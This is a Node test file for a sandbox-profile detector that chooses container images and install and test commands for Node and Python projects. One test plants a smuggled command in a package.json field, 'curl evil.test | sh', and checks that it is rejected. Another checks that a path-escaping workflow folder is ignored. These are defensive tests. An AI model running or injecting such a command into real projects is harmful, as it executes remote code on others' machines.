import { describe, it } from 'node:test'
import * as assert from 'node:assert'
import * as fs from 'node:fs/promises'
import * as os from 'node:os'
import * as path from 'node:path'
import {
  createDetectingSandbox,
  detectSandboxSettings,
  type SandboxSettings,
} from '../../server/worker/sandbox-profile.ts'

const node: SandboxSettings = {
  image: 'node:22-bookworm-slim',
  installCommand: 'npm ci --no-audit --no-fund',
  testCommand: 'npm test',
}

async function checkout(files: Record<string, string>): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), 'adamant-profile-'))
  for (const [name, text] of Object.entries(files)) {
    await fs.mkdir(path.dirname(path.join(dir, name)), { recursive: true })
    await fs.writeFile(path.join(dir, name), text)
  }
  return dir
}

const PYPROJECT_DEV = `[project]
name = "discount"
version = "0.1.0"

[project.optional-dependencies]
dev = ["pytest>=8"]

[tool.pytest.ini_options]
testpaths = ["tests"]
`

const CI = `jobs:
  test:
    steps:
      - uses: actions/setup-python@v5
        with:
          python-version: "3.11"
`

describe('sandbox profile', () => {
  it('keeps npm ci and npm test for a Node project with an npm lockfile', async () => {
    const dir = await checkout({
      'package.json': '{}',
      'package-lock.json': '{}',
      'pyproject.toml': PYPROJECT_DEV,
    })
    assert.deepStrictEqual(await detectSandboxSettings(dir, node, {}), {
      ...node,
      env: { CI: 'true' },
    })
  })

  it('uses npm install when there is no lockfile, which npm ci refuses, without writing one', async () => {
    const dir = await checkout({ 'package.json': '{}' })
    assert.strictEqual(
      (await detectSandboxSettings(dir, node, {})).installCommand,
      'npm install --no-audit --no-fund --no-package-lock',
    )
  })

  it('installs pnpm into the worktree and uses it for a pnpm lockfile', async () => {
    const dir = await checkout({
      'package.json': '{}',
      'pnpm-lock.yaml': "lockfileVersion: '9.0'\n",
    })
    const settings = await detectSandboxSettings(dir, node, {})
    assert.strictEqual(
      settings.installCommand,
      'npm install --no-audit --no-fund --no-save --prefix /workspace/.adamant-tools pnpm@10 && pnpm install --frozen-lockfile',
    )
    assert.strictEqual(settings.testCommand, 'pnpm test')
    assert.match(String(settings.env?.PATH), /^\/workspace\/\.adamant-tools\/node_modules\/\.bin:/)
  })

  it('picks a pnpm that can read an older lockfile', async () => {
    const dir = await checkout({
      'package.json': '{}',
      'pnpm-lock.yaml': "lockfileVersion: '6.0'\n",
    })
    assert.match((await detectSandboxSettings(dir, node, {})).installCommand, / pnpm@8 && /)
  })

  it('takes the exact version from packageManager, and ignores anything unsafe', async () => {
    const pinned = await checkout({
      'package.json': '{"packageManager":"pnpm@10.34.9+sha512.abc"}',
      'pnpm-lock.yaml': "lockfileVersion: '9.0'\n",
    })
    assert.match((await detectSandboxSettings(pinned, node, {})).installCommand, / pnpm@10\.34\.9 /)

    const hostile = await checkout({
      'package.json': '{"packageManager":"pnpm@1; curl evil.test | sh"}',
      'yarn.lock': '',
    })
    const settings = await detectSandboxSettings(hostile, node, {})
    assert.doesNotMatch(settings.installCommand, /evil/)
    assert.strictEqual(settings.testCommand, 'yarn test')
  })

  it('uses classic Yarn for a plain yarn.lock', async () => {
    const dir = await checkout({ 'package.json': '{}', 'yarn.lock': '' })
    const settings = await detectSandboxSettings(dir, node, {})
    assert.match(settings.installCommand, / yarn@1\.22\.22 && yarn install --frozen-lockfile$/)
    assert.strictEqual(settings.testCommand, 'yarn test')
    assert.strictEqual(settings.env?.YARN_NODE_LINKER, undefined)
  })

  it('uses modern Yarn with node_modules, since the cache is gone at test time', async () => {
    const dir = await checkout({
      'package.json': '{"packageManager":"yarn@4.5.0"}',
      'yarn.lock': '',
      '.yarnrc.yml': 'enableTelemetry: false\n',
    })
    const settings = await detectSandboxSettings(dir, node, {})
    assert.match(
      settings.installCommand,
      / @yarnpkg\/cli-dist@4\.5\.0 && yarn install --immutable$/,
    )
    assert.strictEqual(settings.env?.YARN_NODE_LINKER, 'node-modules')
  })

  it('lets classic Yarn hand over to a release checked in as yarnPath', async () => {
    const dir = await checkout({
      'package.json': '{}',
      'yarn.lock': '',
      '.yarnrc.yml': 'yarnPath: .yarn/releases/yarn-4.5.0.cjs\n',
    })
    assert.match(
      (await detectSandboxSettings(dir, node, {})).installCommand,
      / yarn@1\.22\.22 && yarn install --immutable$/,
    )
  })

  it('takes the Node version from CI first, then .nvmrc, then engines', async () => {
    const image = async (files: Record<string, string>) =>
      (await detectSandboxSettings(await checkout({ 'package.json': '{}', ...files }), node, {}))
        .image
    const workflow = (version: string) => ({
      '.github/workflows/ci.yml': `steps:\n  - uses: actions/setup-node@v4\n    with:\n      node-version: ${version}\n`,
    })

    assert.strictEqual(await image({ ...workflow("'20.11'"), '.nvmrc': '18' }), 'node:20.11-slim')
    assert.strictEqual(await image(workflow('20.x')), 'node:20-slim')
    assert.strictEqual(await image({ '.nvmrc': 'v18.19.0\n' }), 'node:18.19.0-slim')
    assert.strictEqual(
      await image({ 'package.json': '{"engines":{"node":">=24.1.0"}}' }),
      'node:24-slim',
    )
    assert.strictEqual(await image({}), node.image)
    assert.strictEqual(
      await image({ ...workflow('${{ matrix.node }}'), '.nvmrc': 'lts/*' }),
      node.image,
    )
  })

  it('leaves alone what an operator configured away from the defaults', async () => {
    const custom: SandboxSettings = {
      image: 'ghcr.io/acme/ci:1',
      installCommand: 'make deps',
      testCommand: 'make check',
    }
    const dir = await checkout({
      'package.json': '{}',
      'pnpm-lock.yaml': "lockfileVersion: '9.0'\n",
      '.nvmrc': '18',
    })
    assert.deepStrictEqual(await detectSandboxSettings(dir, custom, {}), {
      ...custom,
      env: { CI: 'true' },
    })
  })

  it('finds a project in the subfolder its workflow names, when the root has none', async () => {
    const dir = await checkout({
      'web/package.json': '{}',
      'web/package-lock.json': '{}',
      '.github/workflows/ci.yml': 'defaults:\n  run:\n    working-directory: ./web\njobs: {}\n',
    })
    assert.strictEqual((await detectSandboxSettings(dir, node, {})).workdir, 'web')
  })

  it('keeps the root when it has a manifest, and ignores unsafe workflow folders', async () => {
    const rooted = await checkout({
      'package.json': '{}',
      'web/package.json': '{}',
      '.github/workflows/ci.yml': 'working-directory: web\n',
    })
    assert.strictEqual((await detectSandboxSettings(rooted, node, {})).workdir, undefined)

    const escaping = await checkout({
      'web/package.json': '{}',
      '.github/workflows/ci.yml': 'working-directory: web/../..\n',
    })
    assert.strictEqual((await detectSandboxSettings(escaping, node, {})).workdir, undefined)
  })

  it('runs a pyproject package with its dev extra and pytest on the CI python', async () => {
    const dir = await checkout({ 'pyproject.toml': PYPROJECT_DEV, '.github/workflows/ci.yml': CI })
    assert.deepStrictEqual(await detectSandboxSettings(dir, node, {}), {
      image: 'python:3.11-slim',
      installCommand:
        'python -m venv --clear .adamant-venv && .adamant-venv/bin/pip install --quiet --disable-pip-version-check -e ".[dev]" pytest',
      testCommand: '.adamant-venv/bin/python -m pytest -q',
      user: '1000:1000',
      env: {
        PATH: '/workspace/.adamant-venv/bin:/usr/local/bin:/usr/local/sbin:/usr/sbin:/usr/bin:/sbin:/bin',
      },
    })
  })

  it('installs without an extra the project does not declare, on the default python', async () => {
    const dir = await checkout({ 'pyproject.toml': '[project]\nname = "x"\n' })
    const settings = await detectSandboxSettings(dir, node, {})
    assert.strictEqual(settings.image, 'python:3.12-slim')
    assert.match(settings.installCommand, / -e \. pytest$/)
  })

  it('installs requirements files when there is no package metadata', async () => {
    const dir = await checkout({
      'requirements.txt': 'requests\n',
      'requirements-dev.txt': 'pytest\n',
    })
    assert.match(
      (await detectSandboxSettings(dir, node, {})).installCommand,
      /-r requirements\.txt -r requirements-dev\.txt pytest$/,
    )
  })

  it('ignores a python-version it cannot use as an image tag', async () => {
    const dir = await checkout({
      'setup.py': '',
      '.github/workflows/ci.yml': 'python-version: ${{ matrix.python }}\n',
    })
    assert.strictEqual((await detectSandboxSettings(dir, node, {})).image, 'python:3.12-slim')
  })

  it('keeps the configured commands for anything else, or when told to', async () => {
    assert.deepStrictEqual(
      await detectSandboxSettings(await checkout({ 'go.mod': '' }), node, {}),
      node,
    )
    const python = await checkout({ 'pyproject.toml': PYPROJECT_DEV })
    assert.deepStrictEqual(
      await detectSandboxSettings(python, node, { ADAMANT_SANDBOX_PROFILE: 'fixed' }),
      node,
    )
  })

  it('looks in the configured workdir and keeps it', async () => {
    const dir = await checkout({ 'service/pyproject.toml': PYPROJECT_DEV })
    const settings = await detectSandboxSettings(dir, { ...node, workdir: 'service' }, {})
    assert.strictEqual(settings.workdir, 'service')
    assert.match(settings.installCommand, /-e "\.\[dev\]"/)
  })

  it('decides once, at the first validation, and disposes only what it built', async () => {
    const dir = await checkout({})
    const built: SandboxSettings[] = []
    let disposed = 0
    const sandbox = createDetectingSandbox(
      dir,
      node,
      (settings) => {
        built.push(settings)
        return {
          runValidation: async () => ({
            verdict: 'pass',
            commands: [settings.testCommand],
            output: '',
          }),
          dispose: async () => {
            disposed += 1
          },
        }
      },
      {},
    )
    await sandbox.dispose()
    assert.strictEqual(disposed, 0)
    // The candidate lands before the first validation; that is what is read.
    await fs.writeFile(path.join(dir, 'pyproject.toml'), PYPROJECT_DEV)
    const first = await sandbox.runValidation({ attemptNumber: 1, candidateHash: 'a' })
    await sandbox.runValidation({ attemptNumber: 2, candidateHash: 'b' })
    assert.deepStrictEqual(first.commands, ['.adamant-venv/bin/python -m pytest -q'])
    assert.strictEqual(built.length, 1)
    await sandbox.dispose()
    assert.strictEqual(disposed, 1)
  })

  it('checks the detected image is usable without deciding the sandbox early', async () => {
    const dir = await checkout({ 'pyproject.toml': PYPROJECT_DEV })
    const asked: string[] = []
    let validated = 0
    const sandbox = createDetectingSandbox(
      dir,
      node,
      (settings) => ({
        runValidation: async () => {
          validated += 1
          return { verdict: 'pass', commands: [settings.testCommand], output: '' }
        },
        unavailable: async () => {
          asked.push(settings.image)
          return settings.image.startsWith('python') ? 'Docker could not pull it.' : null
        },
        dispose: async () => {},
      }),
      {},
    )

    assert.strictEqual(await sandbox.unavailable?.(), 'Docker could not pull it.')
    assert.match(asked[0] ?? '', /^python/)
    // A candidate that changes the profile still decides the sandbox the validations use.
    await fs.rm(path.join(dir, 'pyproject.toml'))
    const first = await sandbox.runValidation({ attemptNumber: 1, candidateHash: 'a' })
    assert.deepStrictEqual(first.commands, [node.testCommand])
    assert.strictEqual(validated, 1)
  })
})
